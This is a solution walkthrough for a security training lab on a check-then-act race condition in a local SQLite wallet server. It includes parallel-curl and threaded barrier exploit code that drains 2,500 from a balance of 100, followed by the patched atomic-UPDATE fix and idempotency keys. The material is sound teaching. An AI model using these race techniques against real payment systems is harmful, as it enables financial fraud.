# Solution — Lab 10.3 Race condition: double spend with threads

> **Spoiler warning.** This is the full answer. Try both hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–45 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/10-server-side/labs/race-double-spend`. Standard library only (`sqlite3`, `threading`). The server keeps its database in a fresh temporary directory (`/tmp/race-lab-*` on Linux) each time it starts, and deletes it when it exits (Ctrl-C or `kill`), so **restart the server to reset alice's balance to 100**.

---

## 1. The bug in one paragraph

`withdraw()` in `vulnerable/server.py` is a textbook **check-then-act** (TOCTOU) race:

```python
(balance,) = c.execute("SELECT balance FROM wallets WHERE id = 'alice'").fetchone()   # check
fraud_check()                                                                          # ~50 ms
if balance < amount:
    return 409, {"error": "insufficient funds"}
c.execute("UPDATE wallets SET balance = ? WHERE id = 'alice'", (balance - amount,))    # act (stale!)
c.execute("INSERT INTO payouts (wallet, amount) VALUES ('alice', ?)", (amount,))
```

The balance is read into a Python variable, then 50 ms pass, then the code writes `balance_read - amount`. Every request that reads during those 50 ms sees `100`, passes the check, and pays out. Twenty-five simultaneous withdrawals of 100 from a balance of 100 all succeed. The final balance even looks right (0), because each request overwrites it with the same stale value; only the `payouts` ledger shows the 2,500 that left.

## 2. Background you need

The server is a `ThreadingHTTPServer`: each request runs in its own thread, so requests really do run concurrently. The danger is any gap between *reading* shared state and *writing* a decision based on it:

```
 time ─►        0 ms                                 50 ms
 req 1   SELECT balance -> 100 ── fraud_check ──►  100>=100 ✔  UPDATE balance=0   INSERT payout 100
 req 2   SELECT balance -> 100 ── fraud_check ──►  100>=100 ✔  UPDATE balance=0   INSERT payout 100
 ...
 req 25  SELECT balance -> 100 ── fraud_check ──►  100>=100 ✔  UPDATE balance=0   INSERT payout 100
                                                     └── every check used a value that was already out of date
```

The cure is to make "check" and "act" **one atomic step** performed where the shared state lives (the database), so the condition is evaluated against the *current* value while holding a lock. Module README: [section 6, Race conditions](../../README.md#6-race-conditions).

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server and look at the state

```bash
# dir: modules/10-server-side/labs/race-double-spend
python3 vulnerable/server.py 19105 &
PID=$!
curl -s localhost:19105/state; echo
```

```
{"balance": 100, "withdrawn": 0, "count": 0}
```

`balance` is alice's wallet; `withdrawn` and `count` are computed from the `payouts` table (the ledger: one row per payout).

### Step 2 — Mark the check and the act (LAB step 1)

Open `vulnerable/server.py` and find `withdraw()` (quoted in section 1). The **check** is the `SELECT` plus `if balance < amount`. The **act** is the `UPDATE` and `INSERT`. Between them: `fraud_check()`, a `time.sleep(0.05)` standing in for a call to a risk service. Any other request can read the same old balance during that window. Even without the sleep the window exists; the sleep just makes it 50 ms wide so you can hit it reliably with ordinary tools.

### Step 3 — Ten parallel curls

```bash
(for i in $(seq 10); do curl -s -X POST localhost:19105/withdraw -d amount=100 & done; wait); echo
curl -s localhost:19105/state; echo
```

```
{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}{"ok": true, "paid": 100}
{"balance": 0, "withdrawn": 1000, "count": 10}
```

**What it means:** 10 payouts of 100 = 1,000 out of a wallet that held 100. The `( ... ; wait)` subshell matters: a bare `wait` in your main shell would also wait for the background *server* and hang forever (see the troubleshooting table).

**Why the final balance is the wrong thing to look at (LAB step 2):** `balance` is 0, which looks perfectly normal. Every request wrote `100 - 100 = 0`. The ledger (`withdrawn: 1000, count: 10`) is the evidence. Many race bugs are invisible in "current state" and show up only in append-only records. Here's a sneakier version that leaves a plausible-looking but wrong balance. Restart the server first (to reset to 100):

```bash
kill $PID; python3 vulnerable/server.py 19105 & PID=$!; sleep 0.5
(for i in 1 2; do curl -s -X POST localhost:19105/withdraw -d amount=60 & done; wait); echo
curl -s localhost:19105/state; echo
```

```
{"ok": true, "paid": 60}{"ok": true, "paid": 60}
{"balance": 40, "withdrawn": 120, "count": 2}
```

Two withdrawals of 60 from 100 both succeeded, and the balance says 40 as if only one happened. This is a **lost update**: the second `UPDATE` overwrote the first. 120 left, but the books say 60 did.

### Step 4 — Run the barrier exploit

Restart once more so the run starts from 100:

```bash
kill $PID; python3 vulnerable/server.py 19105 & PID=$!; sleep 0.5
python3 exploit/exploit.py 19105; echo "exit code: $?"
kill $PID
```

```
[*] before: {'balance': 100, 'withdrawn': 0, 'count': 0}
[*] 25 concurrent withdrawals of 100: 25 succeeded, statuses=[200]
[*] after:  {'balance': 0, 'withdrawn': 2500, 'count': 25}  (this run: paid 2500, ledger +2500)
EXPLOIT SUCCEEDED: withdrew 2500 from a balance of 100
exit code: 0
```

All 25 won the race. A `threading.Barrier` released every thread at the same instant (explained in section 4).

### Step 5 — The patched server

```bash
python3 patched/server.py 19105 &
PID=$!
(for i in $(seq 10); do curl -s -X POST localhost:19105/withdraw -d amount=100 & done; wait); echo
curl -s localhost:19105/state; echo
```

```
{"ok": true, "paid": 100}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}{"error": "insufficient funds"}
{"balance": 0, "withdrawn": 100, "count": 1}
```

Exactly one payout; nine 409s. Ledger and balance agree. Under the hood:

```
 req 1   fraud_check ─► BEGIN IMMEDIATE (gets write lock) ─► UPDATE ... WHERE balance >= 100  rowcount=1 ─► INSERT ─► COMMIT
 req 2   fraud_check ─► BEGIN IMMEDIATE (waits for lock) ...................................► UPDATE ... rowcount=0 ─► ROLLBACK, 409
 req 3   fraud_check ─► BEGIN IMMEDIATE (waits) ...............................................................► rowcount=0 ─► 409
```

All 10 fraud checks still run in parallel (fast), and only the tiny UPDATE+INSERT is serialized.

### Step 6 — Idempotency keys (LAB step 3)

Restart the patched server to reset the balance, then simulate a client that retries the same request (for example after a timeout):

```bash
kill $PID; python3 patched/server.py 19105 & PID=$!; sleep 0.5
curl -s -X POST localhost:19105/withdraw -d amount=30 -H 'Idempotency-Key: order-42'; echo
curl -s -X POST localhost:19105/withdraw -d amount=30 -H 'Idempotency-Key: order-42'; echo
curl -s localhost:19105/state; echo
```

```
{"ok": true, "paid": 30}
{"ok": true, "paid": 30, "replayed": true}
{"balance": 70, "withdrawn": 30, "count": 1}
```

The retry gets the original answer (`replayed: true`) and no second payout. The key lookup happens *inside* the same `BEGIN IMMEDIATE` transaction, so two simultaneous requests with the same key can't both miss it, and the `UNIQUE` constraint on `payouts.idem_key` is a database-level backstop.

### Step 7 — Exploit and functional check against the patched server

```bash
kill $PID; python3 patched/server.py 19105 & PID=$!; sleep 0.5
python3 exploit/exploit.py 19105; echo "exit code: $?"
python3 exploit/exploit.py 19105; echo "exit code: $?"      # again, same (now drained) server
kill $PID; python3 patched/server.py 19105 & PID=$!; sleep 0.5
python3 exploit/exploit.py 19105 --legit; echo "exit code: $?"
kill $PID
```

```
[*] before: {'balance': 100, 'withdrawn': 0, 'count': 0}
[*] 25 concurrent withdrawals of 100: 1 succeeded, statuses=[200, 409]
[*] after:  {'balance': 0, 'withdrawn': 100, 'count': 1}  (this run: paid 100, ledger +100)
EXPLOIT FAILED: this run withdrew 100, no more than the starting balance of 100
exit code: 1
[*] before: {'balance': 0, 'withdrawn': 100, 'count': 1}
[*] 25 concurrent withdrawals of 100: 0 succeeded, statuses=[409]
[*] after:  {'balance': 0, 'withdrawn': 100, 'count': 1}  (this run: paid 0, ledger +0)
EXPLOIT FAILED: this run withdrew 0, no more than the starting balance of 0
exit code: 1
legit: statuses=[200, 200] state={'balance': 70, 'withdrawn': 30, 'count': 1}
exit code: 0
```

The second exploit run starts from a balance of 0, gets 25 × 409 and correctly reports failure: the exploit only counts what *this* run got out (see section 4). The `--legit` check withdraws 30 twice with the same idempotency key and requires exactly one payout and a balance of 70.

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
N = 25
results, barrier = [], threading.Barrier(N)
threads = [threading.Thread(target=withdraw, args=(port, 100, results, barrier)) for _ in range(N)]
```
Create 25 threads that share one `Barrier(25)`.

```python
def withdraw(port, amount, results, barrier=None, idem=None):
    req = urllib.request.Request(f"http://127.0.0.1:{port}/withdraw", data=f"amount={amount}".encode())
    ...
    if barrier:
        barrier.wait()
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
```
Each thread builds its request first (so that work isn't on the clock), then blocks in `barrier.wait()`. When the 25th thread arrives, all are released together and send at nearly the same moment. That minimizes jitter so all requests land inside each other's 50 ms window. Real attackers go further with HTTP/1.1 last-byte sync or the HTTP/2 single-packet attack (README 6.2).

```python
start = state(port)
...
ok = results.count(200)
paid = ok * 100                                    # what THIS run got out, from its own 200s
ledger = end["withdrawn"] - start["withdrawn"]     # what the ledger says this run paid out
...
if paid > start["balance"]:
    print(f"EXPLOIT SUCCEEDED: withdrew {paid} from a balance of {start['balance']}")
```
Success means **this run** got out more money than the wallet held when it started. `paid` comes from the run's own `200` responses, and the `ledger` delta (payouts recorded during the run) is printed next to it as a cross-check; on the vulnerable server the two agree, which is the step 3 point: the evidence is in the ledger, not the balance. Measuring only this run matters. Comparing the *cumulative* `withdrawn` with the starting balance would falsely report success on a second run against an already-drained patched server (old payouts still in the ledger, balance now 0); step 7 shows that second run correctly failing.

## 5. The fix, explained

```diff
 def withdraw(amount, idem_key=None):
+    fraud_check()                                            # slow work OUTSIDE the critical section
     c = conn()
     try:
-        (balance,) = c.execute("SELECT balance FROM wallets WHERE id = 'alice'").fetchone()   # check
-        fraud_check()
-        if balance < amount:
+        c.execute("BEGIN IMMEDIATE")
+        if idem_key:
+            row = c.execute("SELECT amount FROM payouts WHERE idem_key = ?", (idem_key,)).fetchone()
+            if row:
+                c.execute("ROLLBACK")
+                return 200, {"ok": True, "paid": row[0], "replayed": True}
+        cur = c.execute("UPDATE wallets SET balance = balance - ? WHERE id = 'alice' AND balance >= ?",
+                        (amount, amount))                    # check + act in one statement
+        if cur.rowcount != 1:
+            c.execute("ROLLBACK")
             return 409, {"error": "insufficient funds"}
-        c.execute("UPDATE wallets SET balance = ? WHERE id = 'alice'", (balance - amount,))    # act (stale!)
-        c.execute("INSERT INTO payouts (wallet, amount) VALUES ('alice', ?)", (amount,))
+        c.execute("INSERT INTO payouts (wallet, amount, idem_key) VALUES ('alice', ?, ?)", (amount, idem_key))
+        c.execute("COMMIT")
         return 200, {"ok": True, "paid": amount}
+    except sqlite3.Error:
+        if c.in_transaction:
+            c.execute("ROLLBACK")
+        return 503, {"error": "try again"}
```

Why each change closes the hole:

1. **`UPDATE ... SET balance = balance - ? WHERE ... AND balance >= ?`**: the database reads the *current* balance, checks the condition and writes the new value in one statement under its write lock. There's no Python variable holding a stale copy. `rowcount` says whether it happened (1) or the funds weren't there (0).
2. **`BEGIN IMMEDIATE`**: SQLite takes the write lock at the start of the transaction, so concurrent withdrawals queue up instead of interleaving. The UPDATE and the payout INSERT are in the **same transaction**, so the balance and the ledger can never disagree.
3. **`fraud_check()` moved before the lock**: slow work never sits inside the critical section, so throughput stays high. It's safe because the database re-checks `balance >= amount` atomically after the fraud check, so nothing the fraud check "saw" can be invalidated.
4. **Idempotency key** looked up inside the transaction plus `UNIQUE` on `idem_key`: retries return the original result instead of paying twice.
5. **Rollback on any `sqlite3.Error`** and a 503: a busy/locked database fails closed (no partial payout).
6. The schema already had `CHECK (balance >= 0)`: a last-line backstop. Notice that it didn't help the vulnerable version, because the stale write `100 - 100 = 0` never went negative.

A `threading.Lock` around the old code would also pass this lab, but it only serializes threads in *one process*. Run two server processes (or two hosts) on the same database and the race is back (Hint 2, stretch goal 1).

**What it still does NOT cover:**
- Invariants across **several rows or tables** (coupon table + orders table) need one transaction covering both, `SELECT ... FOR UPDATE`, or `SERIALIZABLE` isolation with retries.
- **Cross-service** money movement needs sagas/outbox patterns with idempotent consumers.
- "At most once" rules (one free trial per account) need **unique constraints**, not "check if exists, then insert".
- The idempotency key isn't scoped to a user or checked against the request body; a real API stores `(user, key) → (request hash, response)` and rejects a reused key with a different body.

## 6. Verify

Race tests should be reliable, not lucky (LAB step 4), so run it a few times:

```bash
# dir: modules/10-server-side/labs/race-double-spend
for i in 1 2 3; do bash test.sh | tail -1; done
bash test.sh
```

Real output:

```
PASS: exploit succeeds on vulnerable, fails on patched
PASS: exploit succeeds on vulnerable, fails on patched
PASS: exploit succeeds on vulnerable, fails on patched
== exploit vs vulnerable ==
[*] before: {'balance': 100, 'withdrawn': 0, 'count': 0}
[*] 25 concurrent withdrawals of 100: 25 succeeded, statuses=[200]
[*] after:  {'balance': 0, 'withdrawn': 2500, 'count': 25}  (this run: paid 2500, ledger +2500)
EXPLOIT SUCCEEDED: withdrew 2500 from a balance of 100
== exploit vs patched ==
[*] before: {'balance': 100, 'withdrawn': 0, 'count': 0}
[*] 25 concurrent withdrawals of 100: 1 succeeded, statuses=[200, 409]
[*] after:  {'balance': 0, 'withdrawn': 100, 'count': 1}  (this run: paid 100, ledger +100)
EXPLOIT FAILED: this run withdrew 100, no more than the starting balance of 100
== functional check vs patched ==
legit: statuses=[200, 200] state={'balance': 70, 'withdrawn': 30, 'count': 1}
PASS: exploit succeeds on vulnerable, fails on patched
```

`test.sh` starts a fresh server (fresh database) for each of the three runs, and each server deletes its `/tmp/race-lab-*` directory when `test.sh` stops it.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| A `for ... & done; wait` line typed without the `( ... )` subshell never returns | In the shell where you started the server with `&`, bare `wait` also waits for the server, which runs forever. | Press Ctrl-C (the server keeps running). Use the subshell form `( for ...; done; wait )`, or start the server in a separate terminal. |
| Exploit against the patched server says `this run withdrew 0` | The server was already drained by an earlier run (balance 0), so every request gets 409. | Correct result; restart the server if you want to see the one legitimate payout again. |
| Only 1–3 vulnerable withdrawals succeed | Requests aren't overlapping (sequential loop, missing `&`, very slow machine). | Use the barrier exploit; make sure each `curl` ends with `&`. |
| Patched server returns `503 {"error": "try again"}` | SQLite lock wait exceeded `timeout=10` under heavy load. | Expected fail-closed behaviour; lower the concurrency or retry. Nothing was paid. |
| Your `threading.Lock` patch passes `test.sh` | One process only. | It's not a real fix; run two server processes on one DB file to see it fail (stretch goal 1). |
| `Address already in use` | Earlier server still on 19105. | `kill $PID` or find it with `ps aux \| grep server.py`. |
| A `/tmp/race-lab-*` directory is left behind | The server was killed with `kill -9` (SIGKILL can't be caught), so its exit cleanup never ran. | Stop servers with Ctrl-C or plain `kill`; remove a stray directory with `rm -rf /tmp/race-lab-XXXX` once that server is gone. |

## 8. Check your understanding

1. After the 10-curl attack the balance was 0, which is "correct". Why is the system still broken, and where is the proof?
<details><summary>Answer</summary>
Each request wrote the same stale `100 - 100`, so the balance can't show how many payouts happened. The `payouts` ledger shows 10 rows totalling 1,000. Reconciling the ledger against balance changes is how you detect this in production.
</details>

2. Why is `UPDATE ... SET balance = balance - ? WHERE balance >= ?` safe when `SELECT` followed by `UPDATE balance = ?` is not?
<details><summary>Answer</summary>
In the single statement, the database evaluates the condition and computes the new value from the current row while holding the write lock, so no other transaction can change it in between. The two-step version decides using a value read earlier that may be stale by the time the write happens.
</details>

3. Why move `fraud_check()` *before* `BEGIN IMMEDIATE` instead of inside the transaction?
<details><summary>Answer</summary>
Holding a database write lock during a 50 ms external call would serialize all withdrawals and cripple throughput (and risk lock timeouts). It's safe to do it outside because the atomic UPDATE re-checks the balance anyway; the fraud check's conclusion doesn't depend on the balance staying constant.
</details>

4. A teammate wraps the vulnerable code in a `threading.Lock`. The tests pass. What do you tell them?
<details><summary>Answer</summary>
It only works inside one process. Production runs several workers/hosts against the same database, and each has its own lock. Put the invariant where the shared state lives (an atomic conditional update, row locks, or a unique constraint), or use a distributed lock with fencing tokens.
</details>

5. What problem do idempotency keys solve that the atomic UPDATE doesn't?
<details><summary>Answer</summary>
The atomic UPDATE stops overdrafts but would still pay twice if the client legitimately retries a withdrawal of 30 from a balance of 100 (both are valid on their own). The idempotency key marks the retry as the *same* operation, so it returns the original result instead of executing again.
</details>
